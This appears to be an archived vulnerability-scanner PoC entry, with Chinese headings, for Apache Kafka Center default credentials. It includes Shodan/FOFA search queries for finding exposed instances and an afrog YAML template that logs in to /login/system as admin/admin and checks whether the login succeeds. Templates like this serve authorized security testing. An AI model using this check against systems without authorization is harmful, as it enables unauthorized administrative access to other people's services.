---
title: 'kafka-center-default-password: Apache Kafka Center Default Password'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Kafka Center
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/kafka-center-default-password.yaml
biupoc_url: https://poc.biu.life/ti/0hvrdIC8nk4BSI3bb_N7IRpyyQbbSpKNfA4UNfLHc--JjRZ90ta7mTg-BSd5WLWu1UQB2FMaLygmwa61JZg72QSB1yVxK9ztus7_pLs
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/kafka_center_default_login/
- https://www.ddosi.org/afrog/
---

# kafka-center-default-password: Apache Kafka Center Default Password

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0hvrdIC8nk4BSI3bb_N7IRpyyQbbSpKNfA4UNfLHc--JjRZ90ta7mTg-BSd5WLWu1UQB2FMaLygmwa61JZg72QSB1yVxK9ztus7_pLs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Kafka Center
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

shodan: http.title:"Kafka Center"fofa: title="Kafka Center"

## PoC

```yaml
id: kafka-center-default-password

info:
  name: Apache Kafka Center Default Password
  author: dhiyaneshDK
  severity: high
  verified: true
  description: |-
    shodan: http.title:"Kafka Center"
    fofa: title="Kafka Center"
  tags: kafka,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /login/system
      headers:
        Content-Type: application/json
      body: |
        {"name":"admin","password":"admin","checkbox":false}
    expression: response.status == 200 && response.content_type.contains('application/json') && response.body.bcontains(b'"code":200') && response.body.bcontains(b'"name":"admin"') && response.body.bcontains(b'"realName":null') && response.body.bcontains(b'"teamIDs":null')
expression: r0()
```

独立文件：[`pocs/2025/2025_kafka-center-default-password-apache-kafka-center-default-password.yaml`](../../pocs/2025/2025_kafka-center-default-password-apache-kafka-center-default-password.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/kafka-center-default-password.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/kafka_center_default_login/
- https://www.ddosi.org/afrog/
